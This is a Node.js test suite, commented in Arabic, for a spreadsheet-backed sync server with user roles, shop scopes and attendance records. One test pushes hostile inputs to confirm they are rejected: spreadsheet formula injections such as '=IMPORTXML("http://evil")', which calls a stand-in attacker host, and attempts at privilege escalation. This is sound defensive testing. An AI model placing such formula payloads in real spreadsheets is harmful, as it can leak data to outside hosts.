#!/usr/bin/env node
/* اختبارات بروتوكول الخادم: node tools/test-server.js */
'use strict';
const assert = require('assert');
const fs = require('fs');
const path = require('path');
const vm = require('vm');
const { run, getSS } = require('./gas-server.js');

const call = (o) => JSON.parse(run('doPost', { postData: { contents: JSON.stringify(o) } }).getContent());
const ok = (o) => { const r = call(o); if (!r.ok) throw new Error(o.action + ': ' + r.code + ' ' + r.error); return r; };
let n = 0;
const t = (name, fn) => { fn(); n++; console.log('  ✓ ' + name); };

// تطابق تشفير كلمة المرور بين المتصفح والخادم
const win = { crypto: require('crypto').webcrypto };
const ctx = vm.createContext({ window: win, console, TextEncoder, Uint8Array, Uint32Array });
vm.runInContext(fs.readFileSync(path.join(__dirname, '..', 'web', 'js', 'util.js'), 'utf8'), ctx);
const U = win.T.U;

console.log('اختبارات الخادم:');
t('ping + التهيئة', () => { const r = ok({ action: 'ping' }); assert.ok(r.version); });
t('تطابق hash كلمة المرور مع المتصفح', () => {
  const users = getSS().getSheetByName('users').getRange(2, 1, 1, 13).getValues()[0];
  assert.strictEqual(U.hashPassword('123456', users[6]), users[7]);
});
t('دخول خاطئ مرفوض', () => { const r = call({ action: 'login', username: 'DADER', password: 'x' }); assert.strictEqual(r.code, 'badlogin'); });
const adm = ok({ action: 'login', username: 'dader', password: '123456', device: 'test' });
t('دخول المدير + mustChange', () => { assert.ok(adm.token); assert.strictEqual(adm.mustChange, true); assert.strictEqual(adm.user.role, 'admin'); });
t('بدون توكن = auth', () => { assert.strictEqual(call({ action: 'pull', since: {} }).code, 'auth'); });

t('سحب أولي يحتوي حساب المدير', () => {
  const r = ok({ action: 'pull', token: adm.token, since: {} });
  assert.ok(r.records.find((x) => x.id === 'sys.staff:dader'));
  assert.deepStrictEqual(r.scopes.sort(), ['att', 'dxn', 'herbs', 'mgr', 'sys']);
  assert.ok(r.epoch);
});

t('إنشاء موظفين (اسم رقمي يبدأ بصفر)', () => {
  ok({ action: 'users.save', token: adm.token, user: { username: 'Ali', name: 'علي', role: 'employee', ws: ['dxn'], rate: 1.2 }, password: 'ali1' });
  ok({ action: 'users.save', token: adm.token, user: { username: '0501', name: 'سالم', role: 'employee', ws: ['herbs'] }, password: '5555' });
  ok({ action: 'users.save', token: adm.token, user: { username: 'mona', name: 'منى', role: 'supervisor', ws: ['dxn', 'herbs'] }, password: 'mona' });
  ok({ action: 'users.save', token: adm.token, user: { username: 'phoneonly', name: 'موظف بدون محل', role: 'employee', ws: [] }, password: 'pppp' });
  const list = ok({ action: 'users.list', token: adm.token }).users;
  assert.ok(list.find((u) => u.username === '0501'), 'اسم 0501 محفوظ كنص');
  assert.strictEqual(list.find((u) => u.username === 'Ali').rate, 1.2);
});
const ali = ok({ action: 'login', username: 'ali', password: 'ali1' });
const salem = ok({ action: 'login', username: '0501', password: '5555' });
const phone = ok({ action: 'login', username: 'phoneonly', password: 'pppp' });
t('دخول الموظفين', () => { assert.ok(ali.token && salem.token); assert.strictEqual(ali.mustChange, false); });
t('الموظف لا يستطيع إدارة المستخدمين', () => { assert.strictEqual(call({ action: 'users.list', token: ali.token }).code, 'forbidden'); });

t('رفع سجلات + الصلاحيات', () => {
  const r = ok({ action: 'push', token: ali.token, records: [
    { id: 'dxn.cash:2026-12-01', c: 'dxn.cash', u: 1, by: 'ali', d: { date: '2026-12-01', cash_after: 50 } },
    { id: 'mgr.invoices:x1', c: 'mgr.invoices', u: 1, d: { amount: 5 } },
    { id: 'sys.settings:general', c: 'sys.settings', u: 1, d: { orgName: 'hack' } },
    { id: 'herbs.sales:s1', c: 'herbs.sales', u: 1, d: {} },
    { id: 'att.days:ali:2026-12-01', c: 'att.days', u: 1, d: { emp: 'ali', date: '2026-12-01', s1_in: '09:00' } },
    { id: 'att.days:mona:2026-12-01', c: 'att.days', u: 1, d: { emp: 'mona', date: '2026-12-01', s1_in: '09:00' } },
    { id: 'sys.staff:ali', c: 'sys.staff', u: 1, d: { role: 'admin' } },
    { id: '=HYPERLINK("x")', c: 'dxn.cash', u: 1, d: {} },
    { id: 'dxn.cash:2026-12-02', c: 'dxn.cash', u: 1, by: '=IMPORTXML("http://evil")', d: { date: '2026-12-02' } },
  ] });
  const m = Object.fromEntries(r.results.map((x) => [x.id, x]));
  assert.ok(m['dxn.cash:2026-12-01'].ok);
  assert.strictEqual(m['mgr.invoices:x1'].code, 'forbidden');
  assert.strictEqual(m['sys.settings:general'].code, 'forbidden');
  assert.strictEqual(m['herbs.sales:s1'].code, 'forbidden');
  assert.ok(m['att.days:ali:2026-12-01'].ok);
  assert.ok(m['att.days:mona:2026-12-01'].ok, 'موظف المحل يسجل حضور زملائه من جهاز المحل');
  assert.ok(m['sys.staff:ali'].ok && m['sys.staff:ali'].ignored);
  assert.strictEqual(m['=HYPERLINK("x")'].code, 'invalid');
  const log = getSS().getSheetByName('log');
  const cells = JSON.stringify(log.cells);
  assert.ok(!cells.includes('#FORMULA'), 'لا حقن معادلات');
});

t('موظف بلا محل يرى ويكتب حضوره فقط', () => {
  const r = ok({ action: 'pull', token: phone.token, since: {} });
  assert.deepStrictEqual(r.scopes.sort(), ['att', 'sys']);
  assert.ok(!r.records.some((x) => x.c === 'att.days'), 'لا يرى حضور غيره');
  const p = ok({ action: 'push', token: phone.token, records: [
    { id: 'att.days:phoneonly:2026-12-01', c: 'att.days', u: 2, d: { emp: 'phoneonly', date: '2026-12-01', s1_in: '09:05' } },
    { id: 'att.days:ali:2026-12-03', c: 'att.days', u: 2, d: { emp: 'ali' } },
  ] });
  assert.ok(p.results[0].ok); assert.strictEqual(p.results[1].code, 'forbidden');
  const r2 = ok({ action: 'pull', token: phone.token, since: r.since });
  assert.deepStrictEqual(r2.records.map((x) => x.id), ['att.days:phoneonly:2026-12-01']);
});

t('موظف الأعشاب لا يرى بيانات DXN ولا الإدارة', () => {
  ok({ action: 'push', token: adm.token, records: [{ id: 'mgr.invoices:i1', c: 'mgr.invoices', u: 3, d: { date: '2026-01-05', amount: 100 } }] });
  const r = ok({ action: 'pull', token: salem.token, since: {} });
  assert.ok(!r.records.some((x) => x.c.startsWith('dxn.') || x.c.startsWith('mgr.')));
  assert.ok(r.records.some((x) => x.c === 'sys.staff'));
});

t('السحب التزايدي (آخر نسخة فقط لكل سجل)', () => {
  const a = ok({ action: 'pull', token: adm.token, since: {} });
  ok({ action: 'push', token: ali.token, records: [{ id: 'dxn.cash:2026-12-01', c: 'dxn.cash', u: 5, d: { date: '2026-12-01', cash_after: 60 } }] });
  ok({ action: 'push', token: ali.token, records: [{ id: 'dxn.cash:2026-12-01', c: 'dxn.cash', u: 6, d: { date: '2026-12-01', cash_after: 70 } }] });
  const b = ok({ action: 'pull', token: adm.token, since: a.since });
  assert.strictEqual(b.records.length, 1);
  assert.strictEqual(b.records[0].d.cash_after, 70);
  const c = ok({ action: 'pull', token: adm.token, since: b.since });
  assert.strictEqual(c.records.length, 0);
});

t('السحب على دفعات (more)', () => {
  const recs = [];
  for (let i = 0; i < 260; i++) recs.push({ id: 'dxn.expenses:e' + i, c: 'dxn.expenses', u: 10, d: { amount: i } });
  ok({ action: 'push', token: adm.token, records: recs });
  let since = {}, all = new Map(), loops = 0, more = true;
  while (more) { const r = ok({ action: 'pull', token: adm.token, since, limit: 100 }); r.records.forEach((x) => all.set(x.id, x)); since = r.since; more = r.more; loops++; }
  assert.ok(loops >= 3);
  assert.strictEqual([...all.keys()].filter((k) => k.startsWith('dxn.expenses:')).length, 260);
});

t('تغيير كلمة المرور', () => {
  assert.strictEqual(call({ action: 'password.change', token: adm.token, oldPassword: 'bad', newPassword: 'abcd' }).code, 'badlogin');
  ok({ action: 'password.change', token: adm.token, oldPassword: '123456', newPassword: 'Taj@2026' });
  assert.strictEqual(call({ action: 'login', username: 'DADER', password: '123456' }).code, 'badlogin');
  assert.strictEqual(ok({ action: 'login', username: 'DADER', password: 'Taj@2026' }).mustChange, false);
});

t('إيقاف حساب يقطع الجلسة', () => {
  ok({ action: 'users.save', token: adm.token, user: { username: 'ali', name: 'علي', role: 'employee', ws: ['dxn'], active: false } });
  assert.strictEqual(call({ action: 'pull', token: ali.token, since: {} }).code, 'auth');
  assert.strictEqual(call({ action: 'login', username: 'ali', password: 'ali1' }).code, 'disabled');
  ok({ action: 'users.save', token: adm.token, user: { username: 'ali', name: 'علي', role: 'employee', ws: ['dxn'], active: true } });
});

t('لا يمكن حذف/تخفيض آخر مدير', () => {
  assert.strictEqual(call({ action: 'users.delete', token: adm.token, username: 'dader' }).code, 'invalid');
  assert.strictEqual(call({ action: 'users.save', token: adm.token, user: { username: 'dader', name: 'x', role: 'employee', ws: [] } }).code, 'invalid');
});

t('حذف مستخدم يصل كحذف لكل الأجهزة', () => {
  const a = ok({ action: 'pull', token: adm.token, since: {} });
  ok({ action: 'users.delete', token: adm.token, username: 'phoneonly' });
  const b = ok({ action: 'pull', token: adm.token, since: a.since });
  const rec = b.records.find((x) => x.id === 'sys.staff:phoneonly');
  assert.ok(rec && rec.del === 1);
  assert.strictEqual(call({ action: 'pull', token: phone.token, since: {} }).code, 'auth');
});

t('القفل بعد محاولات خاطئة', () => {
  for (let i = 0; i < 6; i++) call({ action: 'login', username: 'mona', password: 'wrong' });
  assert.strictEqual(call({ action: 'login', username: 'mona', password: 'mona' }).code, 'locked');
});

t('ضغط قاعدة البيانات يغيّر epoch ويحافظ على البيانات', () => {
  const before = ok({ action: 'pull', token: adm.token, since: {} });
  const ids = new Map(); let since = {}, more = true;
  while (more) { const r = ok({ action: 'pull', token: adm.token, since }); r.records.forEach((x) => ids.set(x.id, x)); since = r.since; more = r.more; }
  const info = ok({ action: 'admin.info', token: adm.token }).info;
  const c = ok({ action: 'admin.compact', token: adm.token });
  assert.ok(c.after < c.before, c.after + ' < ' + c.before);
  const after = ok({ action: 'pull', token: adm.token, since: {} });
  assert.notStrictEqual(after.epoch, before.epoch);
  const ids2 = new Map(); since = {}; more = true;
  while (more) { const r = ok({ action: 'pull', token: adm.token, since }); r.records.forEach((x) => ids2.set(x.id, x)); since = r.since; more = r.more; }
  for (const [id, x] of ids) { if (x.del) continue; assert.deepStrictEqual(ids2.get(id).d, x.d, id); }
  assert.ok(info.records > 0);
});

t('أوراق العرض المقروءة', () => {
  const r = ok({ action: 'admin.views', token: adm.token, modules: { 'dxn.cash': { name: 'جرد المبالغ', layout: 'daily', fields: [{ key: 'cash_after', label: 'بعد', type: 'money' }] } }, staff: { ali: 'علي' } });
  assert.ok(r.sheets >= 2);
  const v = getSS().getSheetByName('عرض - جرد المبالغ');
  assert.ok(v && v.cells[0][0] === 'التاريخ');
});

t('توسيع الورقة عند تجاوز 1000 صف', () => {
  for (let k = 0; k < 4; k++) {
    const recs = [];
    for (let i = 0; i < 300; i++) recs.push({ id: 'dxn.cupping:b' + k + '_' + i, c: 'dxn.cupping', u: 1, d: { n: i } });
    ok({ action: 'push', token: adm.token, records: recs });
  }
  assert.ok(getSS().getSheetByName('log').getLastRow() > 1000);
});

t('الخروج يلغي التوكن', () => {
  const s = ok({ action: 'login', username: '0501', password: '5555' });
  ok({ action: 'logout', token: s.token });
  assert.strictEqual(call({ action: 'pull', token: s.token, since: {} }).code, 'auth');
});

console.log('\nنجحت كل الاختبارات (' + n + ') ✓');
